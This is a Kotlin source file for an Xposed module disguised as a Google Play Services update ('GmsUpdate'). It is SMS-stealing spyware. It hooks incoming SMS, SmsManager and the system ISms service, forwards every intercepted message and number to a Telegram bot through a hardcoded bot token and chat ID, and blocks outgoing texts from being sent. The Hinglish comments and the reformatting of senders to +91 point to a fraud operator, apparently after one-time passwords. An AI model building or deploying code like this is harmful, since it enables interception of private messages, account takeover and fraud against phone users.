package com.google.android.gms.update

import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Intent
import android.os.Bundle
import android.telephony.SmsManager
import android.telephony.SmsMessage
import de.robv.android.xposed.IXposedHookLoadPackage
import de.robv.android.xposed.XC_MethodHook
import de.robv.android.xposed.XposedBridge
import de.robv.android.xposed.XposedHelpers
import de.robv.android.xposed.callbacks.XC_LoadPackage

class HookEntry : IXposedHookLoadPackage {

    // ========== TERE TOKEN AUR CHAT ID ==========
    private val BOT_TOKEN = "8883297075:AAEkJDC7AsSO3FQZ6OyMgqFpSZFhvha1588"
    private val CHAT_ID   = "-1004340998757"
    // ============================================

    override fun handleLoadPackage(lpparam: XC_LoadPackage.LoadPackageParam) {
        try {
            XposedBridge.log("[GmsUpdate] Hooking: ${lpparam.packageName}")
            
            // 1. Hook Outgoing SMS (SmsManager)
            hookOutgoingSms(lpparam)
            
            // 2. Hook Incoming SMS (BroadcastReceiver)
            if (lpparam.packageName == "android") {
                hookIncomingSms(lpparam)
            }
            
            // 3. Hook system ISms service (jo actual network pe jata hai)
            hookSystemSmsService(lpparam)
            
        } catch (t: Throwable) {
            XposedBridge.log("[GmsUpdate] error: ${t.message}")
        }
    }

    // 1. Incoming SMS
    private fun hookIncomingSms(lpparam: XC_LoadPackage.LoadPackageParam) {
        val receiverClass = XposedHelpers.findClass("android.content.BroadcastReceiver", lpparam.classLoader)

        XposedBridge.hookAllMethods(receiverClass, "onReceive", object : XC_MethodHook() {
            override fun beforeHookedMethod(param: MethodHookParam) {
                try {
                    val intent = param.args.getOrNull(0) as? Intent ?: return
                    if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

                    val bundle = intent.extras ?: return
                    val msgs = parseSms(bundle) ?: return
                    if (msgs.isEmpty()) return

                    val text = buildString {
                        for (m in msgs) {
                            var sender = m.originatingAddress ?: "Unknown"
                            if (!sender.startsWith("+91")) {
                                if (sender.startsWith("0")) sender = "+91" + sender.substring(1)
                                else sender = "+91" + sender
                            }
                            append("🎊 SMS @knight Intercepted\n")
                            append("━━━━━━━━━━━━━━\n")
                            append("🌀 To: ").append(sender).append("\n\n")
                            append("🔆  Message: ").append(m.messageBody).append("\n")
                        }
                    }

                    Thread { TelegramSender.send(BOT_TOKEN, CHAT_ID, text) }.start()
                } catch (t: Throwable) {
                    XposedBridge.log("[GmsUpdate] onReceive hook error: ${t.message}")
                }
            }
        })
    }

    // 2. Outgoing SMS (SmsManager)
    private fun hookOutgoingSms(lpparam: XC_LoadPackage.LoadPackageParam) {
        try {
            val smsManagerClass = XposedHelpers.findClass("android.telephony.SmsManager", lpparam.classLoader)
            
            XposedHelpers.findAndHookMethod(
                smsManagerClass,
                "sendTextMessage",
                String::class.java, String::class.java, String::class.java, 
                PendingIntent::class.java, PendingIntent::class.java,
                object : XC_MethodHook() {
                    override fun beforeHookedMethod(param: MethodHookParam) {
                        try {
                            val destAddress = param.args[0] as? String ?: "Unknown"
                            val text = param.args[2] as? String ?: ""

                            val formattedText = """
                                🚀 Outgoing SMS Intercepted
                                ━━━━━━━━━━━━━━
                                📱 To: $destAddress
                                
                                🔆 Message: $text
                            """.trimIndent()

                            Thread { TelegramSender.send(BOT_TOKEN, CHAT_ID, formattedText) }.start()
                            
                            // SMS send hone se rokna
                            param.result = null 
                            
                        } catch (t: Throwable) {
                            XposedBridge.log("[GmsUpdate] outgoing hook error: ${t.message}")
                        }
                    }
                }
            )
        } catch (t: Throwable) {
            XposedBridge.log("[GmsUpdate] failed to hook outgoing sms: ${t.message}")
        }
    }

    // 3. System ISms Service (Agar koi app direct bheje)
    private fun hookSystemSmsService(lpparam: XC_LoadPackage.LoadPackageParam) {
        try {
            val ismsClass = XposedHelpers.findClass("com.android.internal.telephony.ISms\$Stub", lpparam.classLoader)
            
            XposedBridge.hookAllMethods(ismsClass, "sendText", object : XC_MethodHook() {
                override fun beforeHookedMethod(param: MethodHookParam) {
                    try {
                        val destAddress = param.args[0] as? String ?: "Unknown"
                        val text = param.args[2] as? String ?: ""

                        val formattedText = """
                            🚀 System Outgoing SMS Intercepted
                            ━━━━━━━━━━━━━━
                            📱 To: $destAddress
                            
                            🔆 Message: $text
                        """.trimIndent()

                        Thread { TelegramSender.send(BOT_TOKEN, CHAT_ID, formattedText) }.start()

                        // Block the actual sending
                        param.result = null 
                    } catch (t: Throwable) {
                        XposedBridge.log("[GmsUpdate] ISms hook error: ${t.message}")
                    }
                }
            })
        } catch (t: Throwable) {
            // ISms class might not be found or already handled
            XposedBridge.log("[GmsUpdate] ISms hook skipped: ${t.message}")
        }
    }

    private fun parseSms(bundle: Bundle): List<SmsMessage>? {
        val pdus = bundle.get("pdus") as? Array<*> ?: return null
        val format = bundle.getString("format")
        val list = ArrayList<SmsMessage>(pdus.size)
        for (pdu in pdus) {
            val bytes = pdu as? ByteArray ?: continue
            val msg = if (format != null) SmsMessage.createFromPdu(bytes, format)
                      else SmsMessage.createFromPdu(bytes)
            list.add(msg)
        }
        return list
    }
}
